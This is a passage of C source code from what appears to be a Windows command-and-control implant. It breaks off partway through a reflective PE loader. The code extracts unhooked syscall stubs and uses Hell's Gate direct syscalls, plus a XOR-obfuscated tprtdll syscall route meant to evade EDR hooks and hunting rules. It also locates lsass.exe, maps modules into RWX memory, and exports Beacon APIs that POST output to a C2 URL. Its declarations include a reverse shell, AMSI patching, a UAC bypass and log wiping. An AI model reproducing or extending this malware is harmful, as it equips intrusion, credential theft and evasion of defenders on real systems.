    if (!GetSyscallStub("NtWriteVirtualMemory", exportDir, fileData, textSection, rdataSection, stubWriteMem)) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    // Extraer stub de NtProtectVirtualMemory
    char* stubProtectMem = VirtualAlloc(NULL, SYSCALL_STUB_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubProtectMem) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }

    if (!GetSyscallStub("NtProtectVirtualMemory", exportDir, fileData, textSection, rdataSection, stubProtectMem)) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        return FALSE;
    }

    DWORD oldProtect;
    if (!VirtualProtect(stubProtectMem, SYSCALL_STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        return FALSE;
    }

    g_pNtProtectVirtualMemoryUnhooked = (myNtProtectVirtualMemory)stubProtectMem;

    VirtualFree(fileData, 0, MEM_RELEASE);

    // Extraer stub de NtResumeThread
    char* stubResumeThread = VirtualAlloc(NULL, SYSCALL_STUB_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubResumeThread) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        return FALSE;
    }

    if (!GetSyscallStub("NtResumeThread", exportDir, fileData, textSection, rdataSection, stubResumeThread)) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        VirtualFree(stubResumeThread, 0, MEM_RELEASE);
        return FALSE;
    }

    if (!VirtualProtect(stubResumeThread, SYSCALL_STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        VirtualFree(stubResumeThread, 0, MEM_RELEASE);
        return FALSE;
    }

    g_pNtResumeThreadUnhooked = (myNtResumeThread)stubResumeThread;

    if (!VirtualProtect(stubCreateFile, SYSCALL_STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect) ||
        !VirtualProtect(stubWriteMem, SYSCALL_STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        return FALSE;
    }
    // Extraer stub de NtCreateThreadEx
    char* stubCreateThread = VirtualAlloc(NULL, SYSCALL_STUB_SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubCreateThread) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        VirtualFree(stubResumeThread, 0, MEM_RELEASE);
        return FALSE;
    }

    if (!GetSyscallStub("NtCreateThreadEx", exportDir, fileData, textSection, rdataSection, stubCreateThread)) {
        VirtualFree(fileData, 0, MEM_RELEASE);
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        VirtualFree(stubResumeThread, 0, MEM_RELEASE);
        VirtualFree(stubCreateThread, 0, MEM_RELEASE);
        return FALSE;
    }

    if (!VirtualProtect(stubCreateThread, SYSCALL_STUB_SIZE, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        VirtualFree(stubCreateFile, 0, MEM_RELEASE);
        VirtualFree(stubWriteMem, 0, MEM_RELEASE);
        VirtualFree(stubProtectMem, 0, MEM_RELEASE);
        VirtualFree(stubResumeThread, 0, MEM_RELEASE);
        VirtualFree(stubCreateThread, 0, MEM_RELEASE);
        return FALSE;
    }

    g_pNtCreateThreadExUnhooked = (myNtCreateThreadEx)stubCreateThread;
    // Asignar a variables globales
    g_pNtCreateFileUnhooked = (myNtCreateFile)stubCreateFile;
    g_pNtWriteVirtualMemoryUnhooked = (myNtWriteVirtualMemory)(LPVOID)stubWriteMem;

    return TRUE;
}
// Wrapper para reemplazar CreateFileA con NtCreateFile unhooked
HANDLE CreateFileA_Unhooked(LPCSTR lpFileName, DWORD dwDesiredAccess, DWORD dwShareMode, LPSECURITY_ATTRIBUTES lpSecurityAttributes, DWORD dwCreationDisposition, DWORD dwFlagsAndAttributes, HANDLE hTemplateFile)
{
    if (!g_pNtCreateFileUnhooked) {
        // Fallback to CreateFileA if the stub is not available
        return CreateFileA(lpFileName, dwDesiredAccess, dwShareMode, lpSecurityAttributes, dwCreationDisposition, dwFlagsAndAttributes, hTemplateFile);
    }

    UNICODE_STRING fileName;
    RtlInitUnicodeString(&fileName, UTF8ToWide(lpFileName));

    OBJECT_ATTRIBUTES oa;
    // InitializeObjectAttributes(&oa, &fileName, OBJ_CASE_INSENSITIVE, NULL, NULL);
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.RootDirectory = NULL;
    oa.Attributes = OBJ_CASE_INSENSITIVE;
    oa.ObjectName = &fileName;
    oa.SecurityDescriptor = NULL;
    oa.SecurityQualityOfService = NULL;

    IO_STATUS_BLOCK iosb = {0};
    HANDLE hFile = NULL;

    ULONG createOptions = 0;
    if (dwFlagsAndAttributes & FILE_ATTRIBUTE_DIRECTORY) {
        createOptions |= FILE_DIRECTORY_FILE;
    }
    if (!(dwFlagsAndAttributes & FILE_FLAG_OVERLAPPED)) {
        createOptions |= FILE_SYNCHRONOUS_IO_NONALERT;
    }

    NTSTATUS status = g_pNtCreateFileUnhooked(
        &hFile,
        dwDesiredAccess,
        &oa,
        &iosb,
        NULL,
        dwFlagsAndAttributes & 0xFFFF, // FileAttributes
        dwShareMode,
        dwCreationDisposition,
        createOptions,
        NULL,
        0
    );

    if (!NT_SUCCESS(status)) {
        SetLastError(0); // or map the NTSTATUS to a Win32 error code if you wish
        return INVALID_HANDLE_VALUE;
    }

    return hFile;
}
DWORD GetSyscallNumber(PVOID func_addr);
PVOID TprtStub(DWORD ssn);
PVOID TprtStubForCall(DWORD ssn);

// Wrapper para reemplazar WriteProcessMemory con NtWriteVirtualMemory unhooked
BOOL WriteProcessMemory_Unhooked(
    HANDLE hProcess,
    LPVOID lpBaseAddress,
    LPCVOID lpBuffer,
    SIZE_T nSize,
    SIZE_T* lpNumberOfBytesWritten
) {
    // Prefer the tprtdll stub: the syscall then originates in a signed
    // system module instead of ntdll or our own image.
    DWORD ssn = GetSyscallNumber(GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtWriteVirtualMemory"));
    PVOID tprtStub = TprtStubForCall(ssn);
    if (tprtStub) {
        typedef NTSTATUS (NTAPI *NtWriteVirtualMemoryFn)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
        NTSTATUS tprtStatus = ((NtWriteVirtualMemoryFn)tprtStub)(
            hProcess, lpBaseAddress, (PVOID)lpBuffer, nSize, (PSIZE_T)lpNumberOfBytesWritten);
        if (!NT_SUCCESS(tprtStatus)) {
            SetLastError(RtlNtStatusToDosError(tprtStatus));
            return FALSE;
        }
        return TRUE;
    }

    if (!g_pNtWriteVirtualMemoryUnhooked) {
        // Fallback to WriteProcessMemory if the stub is not available
        return WriteProcessMemory(hProcess, lpBaseAddress, lpBuffer, nSize, lpNumberOfBytesWritten);
    }

    NTSTATUS status = g_pNtWriteVirtualMemoryUnhooked(
        hProcess,
        lpBaseAddress,
        (PVOID)lpBuffer,
        nSize,
        (PSIZE_T)lpNumberOfBytesWritten
    );

    if (!NT_SUCCESS(status)) {
        SetLastError(RtlNtStatusToDosError(status));
        return FALSE;
    }

    return TRUE;
}
// User-Agents
const char* USER_AGENTS[] = {
    "$USER_AGENT",
    "$USER_AGENT1",
    "$USER_AGENT2",
    "$USER_AGENT3"
};
#define NUM_USER_AGENTS 4

// Legitimate URLs and User-Agents (as in your Go code)
const char* TRAFFIC_URLS[] = {
    "https://grisuno.github.io/LazyOwn",
    "https://github.com/grisuno/LazyOwn",
    "https://github.com/grisuno/LazyOwnBT",
    "https://github.com/grisuno/ShadowLink"
};
#define NUM_URLS 4

const char* TRAFFIC_UAS[] = {
    "$USER_AGENT",
    "$USER_AGENT1",
    "$USER_AGENT2"
};
#define NUM_UAS 3

// =================================================================================================
// NTAPI Definitions
// =================================================================================================
static jmp_buf exceptionJump;
static LONG WINAPI ExceptionFilter(EXCEPTION_POINTERS *ExceptionInfo) {
    // If it is an access violation
    if (ExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_ACCESS_VIOLATION) {
        longjmp(exceptionJump, 1);
    }
    return EXCEPTION_EXECUTE_HANDLER;
}

// === ESTRUCTURAS NECESARIAS (MinGW-safe) ===


typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB_LDR_DATA {
    DWORD Length;
    DWORD Initialized;
    PVOID SsHandle;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PPEB_LDR_DATA Ldr;
} PEB, *PPEB;

#ifndef NTSTATUS
typedef LONG NTSTATUS;
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef VOID (NTAPI *PAPCFUNC)(ULONG_PTR);
typedef LONG NTSTATUS;

typedef NTSTATUS (NTAPI *NtAllocateVirtualMemory_t)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *NtWriteVirtualMemory_t)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS (NTAPI *NtQueueApcThread_t)(HANDLE, PAPCFUNC, PVOID, PVOID, PVOID);
// Necessario para NtQueryInformationProcess
typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE ProcessHandle,
    ULONG ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);

// Necessario para RtlAdjustPrivilege
typedef NTSTATUS (NTAPI *pRtlAdjustPrivilege)(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN CurrentThread,
    PBOOLEAN Enabled
);
// Estructura para almacenar el contexto de cifrado
struct AES_ctx aes_ctx;
BYTE iv[16];
int ports[] = {80, 443, 22, 21}; 
typedef struct {
    uint8_t Key[32];
    int Valid;
    int Enabled;
} PacketEncryptionContext;

const char* get_shell_cmd() {
    return "cmd.exe";
}

// Variables globales (deben estar definidas en otro lado)

static const char* b64chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

typedef struct {
    char ip[16];
    int port;
    BOOL open;
} PortResult;


// Variables globales
int stealthModeEnabled = 0;  
int iamgroot = 0;
// discoverLocalHosts.c
char* portScanResults = NULL;
char* discoveredLiveHosts = NULL;
static volatile LONG discoveryRunning = 0;
char* result_pwd = NULL;

char* id_atomic;
char* output;
char* error;
char* hostname;
char* ips;
char* user;
char* command;


// ========================
// DECLARACIONES DE FUNCIONES 
// ========================

char* GetIPs();
char* GetHostname();
char* GetUsername();

void overWrite(const char* targetPath, const char* payloadPath);
BOOL EarlyBirdInject(unsigned char* shellcode, int shellcode_len);
BOOL DownloadFromURL(const char* url, const char* filepath);
BOOL handleUpload(const char* command);
char* exec_cmd(const char* cmd);
char* retry_http_request(const char* url, const char* method, const char* data, int max_retries);
BOOL isVMByMAC();
char* GetUsefulSoftware();
void discoverLocalHosts();
BOOL patchAMSI(void);
void tryPrivilegeEscalation();
BOOL checkDebuggers();
BOOL isSandboxEnvironment();
BOOL executeUACBypass(const char* payloadPath);
void obfuscateFileTimestamps(const char* basePath, int depth);
void cleanSystemLogs();
void restartClient();
void selfDestruct();
BOOL startProxy(const char* listenAddr, const char* targetAddr);
BOOL startSocks(int listenPort);
BOOL stopSocks(int listenPort);
void simulateLegitimateTraffic(void* param);
void PortScanner(char* targetIP, int* ports, int numPorts);
char* encrypt_data(const char* data);
char* base64_encode(const unsigned char* data, size_t inputLen);
void scanPort(void* arg);
BOOL isValidUUID(const char* uuid);
unsigned char* DownloadToBuffer(const char* url, DWORD* fileSize);
BOOL is_64bit(BYTE* buffer);
BOOL FileExistsA(const char* filePath);
HMODULE MapDllNameToModule(char* dllName);
void ExecuteTLSCallbacks(PVOID moduleBase);
PVOID MapModuleToMemory(unsigned char* fileBuffer, DWORD fileSize);
BOOL ExecuteModule(PVOID moduleBase);
void __cdecl ReverseShell(void* arg);
void cleanupProxy();
BOOL anti_analysis(void);
HMODULE GetNtdllBase(void);
void handleAdversary(char* command);


// === Beacon API: implementaciones exportables para BOFs ===

__declspec(dllexport) void BeaconDataParse(datap *parser, char *buffer, int size) {
    if (size >= 4) {
        int32_t declared = *(int32_t *)buffer;
        if (declared >= 0 && (declared + 4) == size) {
            /* formato oficial: saltamos los 4 bytes de longitud */
            parser->original = buffer;
            parser->buffer   = buffer + 4;
            parser->length   = declared;
            return;
        }
    }

    parser->original = buffer;
    parser->buffer   = buffer;
    parser->length   = size;
}

__declspec(dllexport) char * BeaconDataPtr(datap * parser, int size) {
    if (parser->length < size) return NULL;
    char * out = parser->buffer;
    parser->buffer += size;
    parser->length -= size;
    return out;
}

__declspec(dllexport) int BeaconDataInt(datap * parser) {
    int * val = (int *)BeaconDataPtr(parser, sizeof(int));
    return val ? *val : 0;
}

__declspec(dllexport) short BeaconDataShort(datap * parser) {
    short * val = (short *)BeaconDataPtr(parser, sizeof(short));
    return val ? *val : 0;
}

__declspec(dllexport) int BeaconDataLength(datap * parser) {
    int * val = (int *)BeaconDataPtr(parser, sizeof(int));
    return val ? *val : 0;
}

__declspec(dllexport) char * BeaconDataExtract(datap * parser, int * size) {
    int len = BeaconDataLength(parser);
    if (len < 0 || len > parser->length) return NULL;
    char * out = parser->buffer;
    parser->buffer += len;
    parser->length -= len;
    if (size) *size = len;
    return out;
}

__declspec(dllexport) void BeaconPrintf(int type, const char * fmt, ...) {
    char buffer[4096] = {0};
    char full_url[512];
    char json[8192];
    va_list args;
    
    va_start(args, fmt);
    int len = vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);
    
    // Manejo de errores de vsnprintf
    if (len < 0) {
        fprintf(stderr, "[ERROR] vsnprintf failed\n");
        return;
    }
    
    // Truncar si es necesario
    if (len >= sizeof(buffer)) {
        len = sizeof(buffer) - 1;
        buffer[len] = '\0';
    }
    
    fputs(buffer, stdout);
    fflush(stdout);

    // While a BOF runs, every call feeds the encrypted tasking response.
    if (g_bof_capture_active)
        bof_capture_append(buffer, (DWORD)len);
    
    // Check sizes before concatenating
    //if (strlen(C2_URL) + strlen(MALEABLE) >= sizeof(full_url)) {
    //    fprintf(stderr, "[ERROR] URL too long\n");
    //    return;
    //}
    
    //strcpy(full_url, C2_URL);
    //strcat(full_url, MALEABLE);
    
    // Escapar JSON y limitar longitud
    //int max_json_content = sizeof(json) - 50;
    //int usable = (len > max_json_content) ? max_json_content : len;
    
    // A function to escape JSON would be ideal here
    //snprintf(json, sizeof(json), "{\\"output\\":\\"%.*s\\"}", usable, buffer);
    
    //char *encrypted = encrypt_data(json);
    //if (encrypted) {
        // retry_http_request(full_url, "POST", encrypted, MAX_RETRIES);
        // No olvides liberar encrypted si es necesario
    //}
}

__declspec(dllexport) void BeaconOutput(int type, const char * data, int len) {
    // Raw BOF bytes (base64 screenshot payloads) stream into the capture
    // buffer first; the legacy unencrypted POST only remains as the
    // no-capture fallback.
    if (g_bof_capture_active) {
        if (len < 0) len = 0;
        if (len > BOF_CAPTURE_MAX) len = BOF_CAPTURE_MAX;
        bof_capture_append(data, (DWORD)len);
        return;
    }
    char * copy = malloc(len + 1);
    if (!copy) return;
    memcpy(copy, data, len);
    copy[len] = 0;

    char json[8192];
    int max = sizeof(json) - 50;
    int usable = (strlen(copy) > max) ? max : strlen(copy);
    snprintf(json, sizeof(json), "{\\"output\\":\\"%.*s\\"}", usable, copy);
    retry_http_request(C2_URL, "POST", json, 1);
    free(copy);
}
// === HELL'S GATE + HELLDESCENT ===
static volatile DWORD __syscall_ssn = 0;
typedef NTSTATUS (NTAPI *SpLsaModeInitialize_t)(ULONG, PULONG, void**, PULONG);
// === MAP DLL NAME TO REAL DLL ===
HMODULE MapDllNameToModule(char* dllName) {
    if (strstr(dllName, "api-ms-win-crt")) {
        return GetModuleHandleA("ucrtbase.dll");
    }
    if (strstr(dllName, "api-ms-win-core")) {
        return GetModuleHandleA("kernel32.dll");
    }
    if (strstr(dllName, "api-ms-win-security")) {
        return GetModuleHandleA("advapi32.dll");
    }
    if (strstr(dllName, "api-ms-win-sspi")) {
        return GetModuleHandleA("secur32.dll");
    }
    if (strstr(dllName, "KERBEROS")) {
        return GetModuleHandleA("SECUR32.DLL");
    }
    if (strstr(dllName, "RPCRT4")) {
        return GetModuleHandleA("RPCRT4.DLL");
    }
    if (strstr(dllName, "CRYPT32")) {
        return GetModuleHandleA("CRYPT32.DLL");
    }
    if (strstr(dllName, "ADVAPI32")) {
        return GetModuleHandleA("ADVAPI32.DLL");
    }
    return LoadLibraryA(dllName);
}

DWORD GetSyscallNumber(PVOID func_addr) {
    if (!func_addr) return 0;
    BYTE* addr = (BYTE*)func_addr;
    for (int i = 0; i < 32; i++) {
        if (addr[i] == 0xB8) {
            return *(DWORD*)(addr + i + 1) & 0xFFFF;
        }
        if (addr[i] == 0xC3) break;
    }
    return 0;
}

// === TPRTDLL SYSCALL ORIGIN (TrustedTwin) ===
// Windows 11 24H2+ ships tprtdll.dll (System32, Microsoft-signed, "Trusted
// App Runtime") with a second complete NT syscall table. Issuing a syscall
// through one of its stubs keeps the syscall instruction inside a signed
// system module instead of our own image, so sensors that hook ntdll stubs
// never see the call. Falls back to Hell's Gate when the DLL or a stub is
// absent (pre-24H2 builds).
#define TPRT_MAX_SSN 0x600
#define TPRT_NAME_XOR 0x79
static PVOID g_tprtStubs[TPRT_MAX_SSN];
static HMODULE g_tprtModule = NULL;
static DWORD g_tprtStubCount = 0;
static BOOL g_tprtInitTried = FALSE;
static PVOID __tprt_stub = NULL;

// "tprtdll.dll" is assembled at runtime: a PE that carries the literal name
// is a hunting indicator (HUNT_tprtdll_Name_In_Foreign_PE).
static const unsigned char OBF_TPRT_NAME[] = { 0x0D, 0x09, 0x0B, 0x0D, 0x1D, 0x15, 0x15, 0x57, 0x1D, 0x15, 0x15 };

static HMODULE LoadTprtModule() {
    char name[sizeof(OBF_TPRT_NAME) + 1];
    for (size_t i = 0; i < sizeof(OBF_TPRT_NAME); i++) {
        name[i] = (char)(OBF_TPRT_NAME[i] ^ TPRT_NAME_XOR);
    }
    name[sizeof(OBF_TPRT_NAME)] = 0;
    HMODULE mod = GetModuleHandleA(name);
    return mod ? mod : LoadLibraryA(name);
}

// Maps syscall number -> stub address inside tprtdll's own NT syscall table.
BOOL InitializeTprtSyscalls() {
    if (g_tprtInitTried) return g_tprtStubCount > 0;
    g_tprtInitTried = TRUE;
    g_tprtModule = LoadTprtModule();
    if (!g_tprtModule) return FALSE;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)g_tprtModule;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)g_tprtModule + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return FALSE;

    BYTE* text = NULL;
    DWORD textSize = 0;
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (memcmp(sec->Name, ".text", 5) == 0) {
            text = (BYTE*)g_tprtModule + sec->VirtualAddress;
            textSize = sec->Misc.VirtualSize;
            break;
        }
    }
    if (!text || textSize < 16) return FALSE;

    for (DWORD i = 0; i + 0x10 < textSize; i++) {
        // x64 stub prologue: mov r10, rcx; mov eax, imm32
        if (text[i] != 0x4C || text[i + 1] != 0x8B || text[i + 2] != 0xD1 || text[i + 3] != 0xB8) continue;
        DWORD ssn = *(DWORD*)(text + i + 4);
        if (ssn >= TPRT_MAX_SSN || g_tprtStubs[ssn]) continue;
        BOOL hasSyscall = FALSE;
        for (DWORD j = i + 8; j + 1 < textSize && j < i + 32; j++) {
            if (text[j] == 0x0F && text[j + 1] == 0x05) { hasSyscall = TRUE; break; }
            if (text[j] == 0xC3) break;
        }
        if (hasSyscall) {
            g_tprtStubs[ssn] = text + i;
            g_tprtStubCount++;
        }
    }

    printf("[%c] syscall origin: tprtdll.dll (%lu stubs)\n",
           g_tprtStubCount ? '+' : '-', (unsigned long)g_tprtStubCount);
    fflush(stdout);
    return g_tprtStubCount > 0;
}

PVOID TprtStub(DWORD ssn) {
    return (ssn > 0 && ssn < TPRT_MAX_SSN) ? g_tprtStubs[ssn] : NULL;
}

// Syscall origin selector: auto (tprtdll when present), forced tprtdll or
// forced Hell's Gate (direct syscall from HellDescentRaw).
#define SYSCALL_ORIGIN_AUTO 0
#define SYSCALL_ORIGIN_TPRT 1
#define SYSCALL_ORIGIN_NTDLL 2
static DWORD g_syscallOriginMode = SYSCALL_ORIGIN_AUTO;

static const char* syscall_origin_mode_name(DWORD mode) {
    if (mode == SYSCALL_ORIGIN_TPRT) return "tprtdll";
    if (mode == SYSCALL_ORIGIN_NTDLL) return "ntdll";
    return "auto";
}

// Effective syscall origin for the current mode (reported to the C2).
static const char* syscall_origin_effective() {
    if (g_syscallOriginMode != SYSCALL_ORIGIN_NTDLL && g_tprtStubCount) return "tprtdll";
    return "ntdll";
}

BOOL set_syscall_origin(const char* name) {
    if (!name || !*name || strcmp(name, "auto") == 0) {
        g_syscallOriginMode = SYSCALL_ORIGIN_AUTO;
    } else if (strcmp(name, "tprtdll") == 0 || strcmp(name, "tprt") == 0) {
        g_syscallOriginMode = SYSCALL_ORIGIN_TPRT;
    } else if (strcmp(name, "ntdll") == 0 || strcmp(name, "hellsgate") == 0 || strcmp(name, "hell") == 0) {
        g_syscallOriginMode = SYSCALL_ORIGIN_NTDLL;
    } else {
        return FALSE;
    }
    return TRUE;
}

// Stub for one call, honoring the selected origin.
PVOID TprtStubForCall(DWORD ssn) {
    if (g_syscallOriginMode == SYSCALL_ORIGIN_NTDLL) return NULL;
    return TprtStub(ssn);
}

DWORD HellsGate(DWORD ssn) {
    __syscall_ssn = ssn;
    __tprt_stub = TprtStubForCall(ssn);
    return ssn;
}

__attribute__((naked))
NTSTATUS HellDescentRaw(
    DWORD64 arg1, DWORD64 arg2, DWORD64 arg3,
    DWORD64 arg4, DWORD64 arg5, DWORD64 arg6
) {
    __asm__ volatile (
        "movq %%rcx, %%r10\n\t"
        "movl __syscall_ssn(%%rip), %%eax\n\t"
        "syscall\n\t"
        "ret\n\t"
        :
        :
        : "rax", "r10", "rcx"
    );
}

NTSTATUS HellDescent(
    DWORD64 arg1, DWORD64 arg2, DWORD64 arg3,
    DWORD64 arg4, DWORD64 arg5, DWORD64 arg6
) {
    PVOID stub = __tprt_stub;
    if (stub) {
        typedef NTSTATUS (NTAPI *TprtStubFn)(DWORD64, DWORD64, DWORD64, DWORD64, DWORD64, DWORD64);
        return ((TprtStubFn)stub)(arg1, arg2, arg3, arg4, arg5, arg6);
    }
    return HellDescentRaw(arg1, arg2, arg3, arg4, arg5, arg6);
}

DWORD GetProcessIdByName(const char* processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe = {0};
    pe.dwSize = sizeof(PROCESSENTRY32);
    if (Process32First(hSnapshot, &pe)) {
        do {
            if (lstrcmpiW(pe.szExeFile, TEXT("lsass.exe")) == 0){
                CloseHandle(hSnapshot);
                return pe.th32ProcessID;
            }
        } while (Process32NextW(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
    return 0;
}
// === EJECUTAR TLS CALLBACKS ===
void ExecuteTLSCallbacks(PVOID moduleBase) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)moduleBase;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)((BYTE*)moduleBase + dos->e_lfanew);
    
    IMAGE_DATA_DIRECTORY* tlsDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (tlsDir->Size == 0 || !tlsDir->VirtualAddress) return;

    IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)((BYTE*)moduleBase + tlsDir->VirtualAddress);
    if (!tls->AddressOfCallBacks) return;

    PIMAGE_TLS_CALLBACK* callbacks = (PIMAGE_TLS_CALLBACK*)tls->AddressOfCallBacks;
    for (DWORD i = 0; callbacks[i]; i++) {
        callbacks[i](moduleBase, DLL_PROCESS_ATTACH, NULL);
    }
}

// === Loads a module into memory ===
PVOID MapModuleToMemory(unsigned char* fileBuffer, DWORD fileSize) {
    IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)fileBuffer;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(fileBuffer + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return NULL;

    DWORD imageSize = ntHeaders->OptionalHeader.SizeOfImage;
    PVOID baseAddress = VirtualAlloc(NULL, imageSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!baseAddress) return NULL;

    // Copiar cabeceras
    memcpy(baseAddress, fileBuffer, ntHeaders->OptionalHeader.SizeOfHeaders);

    // Copiar secciones
    IMAGE_SECTION_HEADER* sections = IMAGE_FIRST_SECTION(ntHeaders);
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (sections[i].PointerToRawData && sections[i].SizeOfRawData) {
            memcpy((BYTE*)baseAddress + sections[i].VirtualAddress,
                   fileBuffer + sections[i].PointerToRawData,
                   sections[i].SizeOfRawData);
        }
    }

    // Reubicaciones
    IMAGE_DATA_DIRECTORY* relocDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (relocDir->Size > 0 && relocDir->VirtualAddress > 0) {
        BYTE* reloc = (BYTE*)baseAddress + relocDir->VirtualAddress;
        BYTE* relocEnd = reloc + relocDir->Size;

        while (reloc < relocEnd && *(DWORD*)reloc) {
            IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)reloc;
            if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;

            DWORD count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
            WORD* entry = (WORD*)(block + 1);

            for (DWORD i = 0; i < count; i++) {
                if ((entry[i] & 0xF000) == 0x3000) {
                    DWORD_PTR* patchAddr = (DWORD_PTR*)((BYTE*)baseAddress + block->VirtualAddress + (entry[i] & 0x0FFF));
                    *patchAddr += (DWORD_PTR)baseAddress - ntHeaders->OptionalHeader.ImageBase;
                }
            }
            reloc += block->SizeOfBlock;
        }
    }

    // Resolver IAT
    IMAGE_DATA_DIRECTORY* importDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (importDir->Size > 0 && importDir->VirtualAddress > 0) {
        IMAGE_IMPORT_DESCRIPTOR* importDesc = (IMAGE_IMPORT_DESCRIPTOR*)((BYTE*)baseAddress + importDir->VirtualAddress);

        for (; importDesc->Name; importDesc++) {
            char* dllName = (char*)((BYTE*)baseAddress + importDesc->Name);
            printf("[I] Cargando DLL: %s\n", dllName);
            fflush(stdout);

            HMODULE hDll = MapDllNameToModule(dllName);
            if (!hDll) {
                printf("[-] No se pudo cargar: %s\n", dllName);
                fflush(stdout);
                VirtualFree(baseAddress, 0, MEM_RELEASE);
                return NULL;
            }

            IMAGE_THUNK_DATA* origThunk = (IMAGE_THUNK_DATA*)((BYTE*)baseAddress + importDesc->OriginalFirstThunk);
            IMAGE_THUNK_DATA* firstThunk = (IMAGE_THUNK_DATA*)((BYTE*)baseAddress + importDesc->FirstThunk);

            if (!origThunk || !firstThunk) continue;

            for (; origThunk->u1.AddressOfData; origThunk++, firstThunk++) {
                if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG) {
